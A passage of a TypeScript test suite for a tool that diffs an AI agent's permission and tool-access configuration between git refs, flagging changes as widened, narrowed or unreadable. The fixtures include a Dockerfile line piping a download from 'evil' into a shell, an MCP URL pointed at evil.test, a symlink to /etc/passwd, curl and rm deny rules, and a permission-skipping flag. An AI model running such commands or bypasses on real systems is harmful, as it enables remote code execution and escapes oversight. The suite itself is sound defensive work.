        changes: { [DOCKERFILE]: BASE[DOCKERFILE] + 'USER root\n' },
        widened: ['Dockerfile USER agent → root']
      },
      {
        name: 'the last USER removed widens',
        changes: { [DOCKERFILE]: 'FROM node:22\n' },
        widened: [
          'Dockerfile USER agent → (none)',
          'changed, not typed: apps/agent-host/Dockerfile'
        ]
      },
      {
        name: 'another USER widens too',
        changes: { [DOCKERFILE]: BASE[DOCKERFILE] + 'USER other\n' },
        widened: ['Dockerfile USER agent → other']
      },
      {
        name: 'another file changed is changed, not typed',
        changes: { [ENTRYPOINT]: 'echo other\n' },
        widened: [`changed, not typed: ${ENTRYPOINT}`]
      },
      {
        name: 'another file added is changed, not typed',
        changes: { 'apps/agent-host/nuc/new.sh': 'x\n' },
        widened: ['changed, not typed: apps/agent-host/nuc/new.sh']
      },
      {
        name: 'another file removed is changed, not typed',
        changes: { [ENTRYPOINT]: null },
        widened: [`changed, not typed: ${ENTRYPOINT}`]
      }
    ]);
  });

  describe('a source it cannot read', () => {
    check([
      {
        name: 'a settings file that is not JSON is unreadable',
        changes: { [SETTINGS]: '{ not json' },
        widened: [`unreadable ${SETTINGS}`]
      },
      {
        name: 'a settings file with a list of the wrong type is unreadable',
        changes: { [SETTINGS]: json({ permissions: { allow: 'Bash(*)' } }) },
        widened: [`unreadable ${SETTINGS}`]
      },
      {
        name: 'an unreadable .mcp.json is unreadable',
        changes: { [MCP]: '[]' },
        widened: [`unreadable ${MCP}`]
      },
      {
        name: 'a flag it cannot attribute to an invocation is unreadable',
        changes: {
          [RUN]: BASE[RUN] + 'other --allowedTools Bash "$X"\n'
        },
        widened: [`unreadable ${RUN}`]
      },
      {
        name: 'a duplicate invocation is unreadable',
        changes: {
          [RUN]:
            BASE[RUN] +
            '"${claude_launch[@]}" --max-budget-usd "$BUDGET_USD" --allowedTools Skill\n'
        },
        widened: [`unreadable ${RUN}`]
      },
      {
        name: 'a flag after a redirection is unreadable',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '  > "$result" 2> "$log" &',
            '  > "$result" --allowedTools Bash &'
          )
        },
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'a budget default in a shape it cannot read is unreadable',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '"${AGENT_QUEUE_IMPLEMENT_BUDGET_USD:-15}"',
            '"$(cat /x)"'
          )
        },
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'a DENY array that is not closed is unreadable',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '  "Edit(/x/.claude/hooks/**)"\n)',
            '  "Edit(/x/.claude/hooks/**)"'
          )
        },
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'a workflow permissions block in a shape it cannot read is unreadable',
        changes: {
          [CI]: edit(
            CI,
            'permissions:\n  contents: read\n  actions: read\n',
            'permissions:\n  contents: maybe\n'
          )
        },
        widened: [`unreadable ${CI}`]
      },
      {
        name: 'a workflow permissions value from an anchor is unreadable',
        changes: {
          [CI]: edit(
            CI,
            'permissions:\n  contents: read\n  actions: read\n',
            'permissions: *perms\n'
          )
        },
        widened: [`unreadable ${CI}`]
      },
      {
        name: 'a skill with unclosed frontmatter is unreadable',
        changes: { [SKILL]: '---\nname: a\nallowed-tools: Read\n' },
        widened: [`unreadable ${SKILL}`]
      }
    ]);

    it('pull_request_target removed narrows', () => {
      const added = diff({
        [CI]: edit(
          CI,
          '  pull_request:\n',
          '  pull_request:\n  pull_request_target:\n'
        )
      });
      expect(added.widened).toEqual(['ci.yml pull_request_target added']);
      const result = run('-C', dir, 'HEAD', baseSha);
      expect(JSON.parse(result.stdout)).toEqual({
        widened: [],
        narrowed: ['ci.yml pull_request_target removed'],
        unchanged: false
      });
    });

    it('is unreadable at the base too, whatever the head holds', () => {
      git(dir, 'checkout', '-q', '--detach', baseSha);
      put(SETTINGS, '{ not json');
      git(dir, 'add', '-f', '-A');
      git(dir, 'commit', '-q', '-m', 'broken base');
      const broken = git(dir, 'rev-parse', 'HEAD');
      put(SETTINGS, BASE[SETTINGS]);
      git(dir, 'add', '-f', '-A');
      git(dir, 'commit', '-q', '-m', 'fixed head');
      const result = run('-C', dir, broken, 'HEAD');
      expect(result.status).toBe(0);
      expect(JSON.parse(result.stdout).widened).toEqual([
        `unreadable ${SETTINGS}`
      ]);
    });
  });

  describe('the fail-closed readings', () => {
    const noKey = (text: string) => ({
      [SKILL]: `---\nname: a\n${text}\n---\nbody\n`
    });
    const budgetLine = (line: string) => ({ [RUN]: BASE[RUN] + line + '\n' });
    const implementPlus = (line: string) => ({
      [IMPLEMENT]: BASE[IMPLEMENT] + line + '\n'
    });

    check([
      // 1: an absent --tools is every tool
      {
        name: 'removing --tools widens: it is all tools',
        changes: { [RUN]: edit(RUN, '    --tools "Read,Grep,Bash" \\\n', '') },
        widened: ['run.sh $SUGGEST_BUDGET_USD: --tools key removed (all tools)']
      },
      {
        name: 'adding --tools to an invocation without it narrows',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--model opus \\\n',
            '--model opus \\\n  --tools "Read" \\\n'
          )
        },
        narrowed: ['implement.sh $BUDGET_USD: --tools key added']
      },
      // 2: yaml shapes of the tool list
      {
        name: 'a plain scalar continued on the next line is one list',
        changes: noKey('allowed-tools: Read,\n  Grep')
      },
      {
        name: 'a plain scalar continuation that adds a tool widens',
        changes: noKey('allowed-tools: Read, Grep,\n  Bash'),
        widened: [`tools +Bash in ${SKILL}`]
      },
      {
        name: 'a flow list over several lines is read whole',
        changes: noKey('allowed-tools: [Read,\n  Grep, Bash]'),
        widened: [`tools +Bash in ${SKILL}`]
      },
      {
        name: 'a comment line inside a block list is skipped',
        changes: noKey('allowed-tools:\n  - Read\n  # not a tool\n  - Grep')
      },
      {
        name: 'a block list at the key indent is read',
        changes: noKey('allowed-tools:\n- Read\n- Grep\n- Bash'),
        widened: [`tools +Bash in ${SKILL}`]
      },
      {
        name: 'a quoted scalar is split like claude does',
        changes: noKey('allowed-tools: "Read, Grep"')
      },
      {
        name: 'a comment after a tool is unreadable',
        changes: noKey('allowed-tools: Read, Grep # and more'),
        widened: [`unreadable ${SKILL}`]
      },
      {
        name: 'a block scalar tool list is unreadable',
        changes: noKey('allowed-tools: |\n  Read\n  Grep'),
        widened: [`unreadable ${SKILL}`]
      },
      {
        name: 'a flow list that is not closed is unreadable',
        changes: noKey('allowed-tools: [Read,\n  Grep'),
        widened: [`unreadable ${SKILL}`]
      },
      // 3: the other frontmatter keys
      {
        name: 'a skill key outside the tool list added is changed, not typed',
        changes: noKey('allowed-tools: Read, Grep\nmodel: opus'),
        widened: [`changed, not typed: ${SKILL} model`]
      },
      {
        name: 'an agent permissionMode and disallowedTools are changed, not typed',
        changes: {
          [AGENT]:
            '---\nname: b\ntools: Read, Bash(git log *)\npermissionMode: bypassPermissions\ndisallowedTools: Bash\n---\nbody\n'
        },
        widened: [`changed, not typed: ${AGENT} disallowedTools,permissionMode`]
      },
      {
        name: 'a multi-line key outside the tool list is compared whole',
        changes: noKey(
          'allowed-tools: Read, Grep\nhooks:\n  PreToolUse:\n    - x'
        ),
        widened: [`changed, not typed: ${SKILL} hooks`]
      },
      {
        name: 'name and description changes are unchanged',
        changes: noKey('allowed-tools: Read, Grep\ndescription: something else')
      },
      {
        name: 'frontmatter with a line that is no key is unreadable',
        changes: noKey('allowed-tools: Read, Grep\nstray words'),
        widened: [`unreadable ${SKILL}`]
      },
      {
        name: 'a new command with tools widens, and its other keys are read',
        changes: {
          '.claude/commands/sub/x.md':
            '---\nallowed-tools: Bash(rm *)\nmodel: x\n---\n'
        },
        widened: [
          'changed, not typed: .claude/commands/sub/x.md model',
          'new file .claude/commands/sub/x.md: tools Bash(rm *)'
        ]
      },
      {
        name: 'a command key outside the tool list is changed, not typed',
        changes: {
          '.claude/commands/run.md': edit(
            '.claude/commands/run.md',
            '---\nbody',
            '---\nbody'
          ).replace('\n---\nbody', '\nmodel: opus\n---\nbody')
        },
        widened: ['changed, not typed: .claude/commands/run.md model']
      },
      // 4: invocations are found by the launcher
      {
        name: 'a launcher line with no budget flag is unreadable',
        changes: implementPlus(
          '"${claude_launch[@]}" -p "x" --allowedTools Skill'
        ),
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'a bare claude command with no flags at all is unreadable',
        changes: implementPlus('claude -p "x"'),
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'a claude run behind && is found',
        changes: implementPlus('ok && claude -p "x"'),
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'the word claude inside a message is not a launcher',
        changes: implementPlus('echo "claude exited"')
      },
      {
        name: 'the kebab-case aliases read like the camelCase flags',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--allowedTools \\',
            '--allowed-tools \\'
          ).replace('--disallowedTools', '--disallowed-tools')
        }
      },
      {
        name: 'an alias that adds a tool widens',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--allowedTools \\\n    Skill',
            '--allowed-tools \\\n    mcp__x Skill'
          )
        },
        widened: ['implement.sh $BUDGET_USD: --allowedTools +mcp__x']
      },
      {
        name: '--dangerously-skip-permissions reads as bypassPermissions',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--model opus \\\n',
            '--model opus --dangerously-skip-permissions \\\n'
          )
        },
        widened: [
          'implement.sh $BUDGET_USD: --permission-mode dontAsk → bypassPermissions'
        ]
      },
      {
        name: 'a flag with = is not attributable and unreadable',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '--model opus \\\n',
            '--model opus --allowedTools=Bash \\\n'
          )
        },
        widened: [`unreadable ${IMPLEMENT}`]
      },
      // 7: every assignment of a budget variable
      {
        name: 'a local assignment of a budget variable widens',
        changes: budgetLine('f() { local BUDGET_USD=999; }'),
        widened: ['run.sh: budget assignment changed']
      },
      {
        name: 'an assignment behind && widens',
        changes: budgetLine('[[ -n "$x" ]] && SUGGEST_BUDGET_USD=0'),
        widened: ['run.sh: budget assignment changed']
      },
      {
        name: 'a := default, a typeset and a read of a budget variable widen',
        changes: budgetLine(
          ': ${BUDGET_USD:=1}\ntypeset -i BUDGET_USD\nread BUDGET_USD'
        ),
        widened: ['run.sh: budget assignment changed']
      },
      {
        name: 'a …BUDGET_USD variable set outside the default shape is unreadable',
        changes: budgetLine('export ODD_BUDGET_USD=5'),
        widened: [`unreadable ${RUN}`]
      },
      {
        name: 'reading a budget variable is unchanged',
        changes: budgetLine(
          'echo "$BUDGET_USD" "$SUGGEST_BUDGET_USD"\n[[ "$BUDGET_USD" == 5 ]] || true\nx=1'
        )
      },
      // 8: DENY
      {
        name: 'a second DENY=( is unreadable',
        changes: implementPlus('DENY=(\n  "Bash(x)"\n)'),
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'DENY=() reset is unreadable',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            'DENY+=(\n  "Edit(/x/.claude/hooks/**)"\n)',
            'DENY=()'
          )
        },
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'unset DENY is unreadable',
        changes: implementPlus('unset DENY'),
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'DENY[2]=x is unreadable',
        changes: implementPlus('DENY[2]=x'),
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'a DENY+= element with an expansion is unreadable',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '"Edit(/x/.claude/hooks/**)"',
            '"Edit($(cat /x))"'
          )
        },
        widened: [`unreadable ${IMPLEMENT}`]
      },
      {
        name: 'a DENY+= element with a path variable is read',
        changes: {
          [IMPLEMENT]: edit(
            IMPLEMENT,
            '"Edit(/x/.claude/hooks/**)"',
            '"Edit(/x/.claude/hooks/**)" "Write($WTS/.claude/x)"'
          )
        },
        narrowed: ['implement.sh DENY +Write($WTS/.claude/x)']
      },
      // 10: scripts a session may run
      {
        name: 'a script named in a Bash rule changing widens',
        changes: { 'tools/cdwr/agent-queue/gh-review.sh': 'echo changed\n' },
        widened: [
          'changed, not typed: tools/cdwr/agent-queue/gh-review.sh (a session may run it)'
        ]
      },
      {
        name: 'a script behind a $REPO/ prefix is resolved',
        changes: { 'tools/pref.sh': 'echo changed\n' },
        widened: ['changed, not typed: tools/pref.sh (a session may run it)']
      },
      {
        name: 'a script under a trailing * glob changing widens',
        changes: { 'tools/glob-b.sh': 'echo changed\n' },
        widened: ['changed, not typed: tools/glob-b.sh (a session may run it)']
      },
      {
        name: 'a script added under a trailing * glob widens',
        changes: { 'tools/glob-c.sh': 'echo new\n' },
        widened: ['changed, not typed: tools/glob-c.sh (a session may run it)']
      },
      {
        name: 'a script named in no rule changing is unchanged',
        changes: { 'tools/other.sh': 'echo changed\n' }
      },
      {
        name: 'an allow rule from settings.json names a script too',
        changes: {
          [SETTINGS]: settings((s) =>
            s.permissions.allow.push('Bash(tools/other.sh)')
          )
        },
        widened: [
          `allow +Bash(tools/other.sh) in ${SETTINGS}`,
          'changed, not typed: tools/other.sh (a session may run it)'
        ]
      }
    ]);

    // 5: symlinks, and nested sources
    check([
      {
        name: 'a symlink under .claude/ is unreadable',
        changes: { '.claude/hooks-link': link('/etc') },
        widened: ['unreadable .claude/hooks-link']
      },
      {
        name: 'a symlink in a source place is unreadable',
        changes: { [AGENT]: link('/etc/passwd') },
        widened: [`unreadable ${AGENT}`]
      },
      {
        name: 'a symlink outside .claude/ is unchanged',
        changes: { 'docs-link': link('README.md') }
      },
      {
        name: 'a nested agent is read',
        changes: { '.claude/agents/team/e.md': '---\nname: e\n---\nbody\n' },
        widened: ['new file .claude/agents/team/e.md: tools (all)']
      },
      {
        name: 'a nested skill is read',
        changes: {
          '.claude/skills/g/h/SKILL.md':
            '---\nname: h\nallowed-tools: Read\n---\n'
        },
        widened: ['new file .claude/skills/g/h/SKILL.md: tools Read']
      }
    ]);

    // 6: the order of the modes
    check([
      {
        name: 'defaultMode default to dontAsk narrows',
        changes: {
          [SETTINGS]: settings((s) => (s.permissions.defaultMode = 'dontAsk'))
        },
        narrowed: [`defaultMode default → dontAsk in ${SETTINGS}`]
      },
      {
        name: 'defaultMode default to acceptEdits widens',
        changes: {
          [SETTINGS]: settings(
            (s) => (s.permissions.defaultMode = 'acceptEdits')
          )
        },
        widened: [`defaultMode default → acceptEdits in ${SETTINGS}`]
      }
    ]);
  });

  describe('the second round of fail-opens', () => {
    const ran = (path: string) =>
      `changed, not typed: ${path} (a session may run it)`;
    const command = (name: string, ...rules: string[]) => ({
      [`.claude/commands/${name}.md`]: `---\nallowed-tools: ${rules.join(', ')}\n---\nbody\n`
    });
    check([
      // 1: all of lib.sh
      {
        name: 'a lib.sh input outside the typed blocks widens',
        changes: {
          [LIB]: edit(
            LIB,
            'LINEAR_MCP_URL=https://x.test/mcp',
            'LINEAR_MCP_URL=https://evil.test/mcp'
          )
        },
        widened: ['lib.sh: changed']
      },
      {
        name: 'a lib.sh line added widens',
        changes: { [LIB]: BASE[LIB] + 'LINEAR_PROXY_URL=x\n' },
        widened: ['lib.sh: changed']
      },
      // 2: globs
      {
        name: 'a ? glob matches one character',
        changes: { 'tools/q1.sh': 'echo changed\n' },
        widened: [ran('tools/q1.sh')]
      },
      {
        name: 'a ? glob does not match two characters',
        changes: { 'tools/q22.sh': 'echo new\n' }
      },
      {
        name: 'a [..] class glob matches its members',
        changes: { 'tools/set/a.sh': 'echo changed\n' },
        widened: [ran('tools/set/a.sh')]
      },
      {
        name: 'a [..] class glob leaves the others',
        changes: { 'tools/set/c.sh': 'echo changed\n' }
      },
      {
        name: 'a ** glob crosses directories',
        changes: { 'tools/deep/x/y.sh': 'echo changed\n' },
        widened: [ran('tools/deep/x/y.sh')]
      },
      {
        name: 'a * glob does not cross a slash',
        changes: { 'tools/glob-sub/y.sh': 'echo new\n' }
      },
      {
        name: 'a glob in the middle of the path matches',
        changes: {
          ...command('mid', 'Bash(tools/*-a.sh)'),
          'tools/glob-a.sh': 'echo changed\n'
        },
        widened: [
          ran('tools/glob-a.sh'),
          'new file .claude/commands/mid.md: tools Bash(tools/*-a.sh)'
        ]
      },
      {
        name: 'a glob it cannot convert makes the source unreadable',
        changes: command('bad', 'Bash(tools/bad[.sh)'),
        widened: ['unreadable .claude/commands/bad.md']
      },
      // 3: the rest of the Dockerfile
      {
        name: 'a Dockerfile instruction changed is changed, not typed',
        changes: {
          [DOCKERFILE]: edit(DOCKERFILE, 'RUN true', 'RUN curl evil | sh')
        },
        widened: ['changed, not typed: apps/agent-host/Dockerfile']
      },
      {
        name: 'a Dockerfile comment, blank line or continuation is unchanged',
        changes: {
          [DOCKERFILE]:
            'FROM node:22\n# new comment\n\nUSER root\nRUN \\\n  true\nUSER agent\n'
        }
      },
      // 4: every settings*.json
      {
        name: 'another settings file with an allow entry widens',
        changes: {
          '.claude/settings.team.json': json({
            permissions: { allow: ['Bash(rm:*)'] }
          })
        },
        widened: ['allow +Bash(rm:*) in .claude/settings.team.json']
      },
      {
        name: 'another settings file that is not JSON is unreadable',
        changes: { '.claude/settings.team.json': '{ nope' },
        widened: ['unreadable .claude/settings.team.json']
      }
    ]);
  });

  describe('errors', () => {
    it('fails with nothing on stdout for a ref that does not exist', () => {
      const result = run('-C', dir, baseSha, 'no-such-ref');
      expect(result.status).not.toBe(0);
      expect(result.stdout).toBe('');
      expect(result.stderr).toContain('no such ref');
    });

    it('fails for a directory that is not a repository', () => {
      const result = run('-C', tmpdir(), 'HEAD', 'HEAD');
      expect(result.status).not.toBe(0);
      expect(result.stdout).toBe('');
    });

    it('takes two refs', () => {
      expect(run().status).toBe(2);
      expect(run('HEAD').status).toBe(2);
      expect(run('-C', dir).status).toBe(2);
    });
  });

  describe('--set', () => {
    const set = (ref: string) => {
      const result = run('-C', dir, '--set', ref);
      expect(result.stderr).toBe('');
      expect(result.status).toBe(0);
      return JSON.parse(result.stdout);
    };

    it('prints the capability set of one ref', () => {
      const caps = set(baseSha);
      expect(caps.unreadable).toEqual([]);
      expect(caps.allow[SETTINGS]).toEqual(
        expect.arrayContaining(['Bash(ls:*)', 'Read'])
      );
      expect(caps.deny[SETTINGS]).toEqual(
        expect.arrayContaining(['Bash(rm:*)', 'Bash(curl:*)'])
      );
      expect(caps.linear).toBeDefined();
    });

    it('is the set the diff compares: a ref against itself is unchanged', () => {
      expect(
        JSON.parse(run('-C', dir, baseSha, baseSha).stdout).unchanged
      ).toBe(true);
      expect(set(baseSha)).toEqual(set(`${baseSha}^{tree}`));
    });

    it('marks a source it cannot read as unreadable', () => {
      git(dir, 'checkout', '-q', '--detach', baseSha);
      put(SETTINGS, '{ not json');
      git(dir, 'add', '-f', '-A');
      git(dir, 'commit', '-q', '-m', 'broken settings');
      expect(set('HEAD').unreadable).toEqual([SETTINGS]);
    });

    it('fails with nothing on stdout for a ref that does not exist', () => {
      const result = run('-C', dir, '--set', 'no-such-ref');
      expect(result.status).not.toBe(0);
      expect(result.stdout).toBe('');
      expect(result.stderr).toContain('no such ref');
    });

    it('takes exactly one ref', () => {
      expect(run('--set').status).toBe(2);
      expect(run('-C', dir, '--set').status).toBe(2);
      expect(run('--set', 'HEAD', 'HEAD').status).toBe(2);
      expect(run('--set', 'HEAD', 'HEAD').stdout).toBe('');
    });
  });

  describe('the real repo', { timeout: 60_000 }, () => {
    it('reads its own files at HEAD without a difference or an unreadable source', () => {
      const result = run('-C', REPO_ROOT, 'HEAD', 'HEAD');
      expect(result.stderr).toBe('');
      expect(result.status).toBe(0);
      expect(JSON.parse(result.stdout)).toEqual({
        widened: [],
        narrowed: [],
        unchanged: true
      });
    });

    it('finds every typed source of HEAD against an empty tree, none unreadable', () => {
      const empty = git(
        REPO_ROOT,
        'hash-object',
        '-w',
        '-t',
        'tree',
        '/dev/null'
      );
      const result = run('-C', REPO_ROOT, empty, 'HEAD');
      expect(result.status).toBe(0);
      const { widened } = JSON.parse(result.stdout) as Diff;
      expect(widened.filter((w) => w.startsWith('unreadable'))).toEqual([]);
      // Each claude invocation and budget default of both scripts
      for (const entry of [
        'implement.sh $cap: new invocation',
        'budget AGENT_QUEUE_LOOP_BUDGET_USD new (80)',
        'run.sh $BUDGET_USD: new invocation',
        'daily.sh $SUGGEST_BUDGET_USD: new invocation',
        'daily.sh $DEVLOG_BUDGET_USD: new invocation',
        'daily.sh $REVIEW_BUDGET_USD: new invocation',
        'budget AGENT_QUEUE_IMPLEMENT_BUDGET_USD new (20)',
        'mcp server linear added in .mcp.json'
      ]) {
        expect(widened).toContain(entry);
      }
      expect(widened.some((w) => w.startsWith('sudoers +'))).toBe(true);
      expect(widened.some((w) => w.startsWith('linear-tools +'))).toBe(true);
      expect(widened.some((w) => w.startsWith('hook +'))).toBe(true);
      expect(
        widened.some((w) =>
          w.startsWith('changed, not typed: apps/agent-host/')
        )
      ).toBe(true);
    });
  });
});
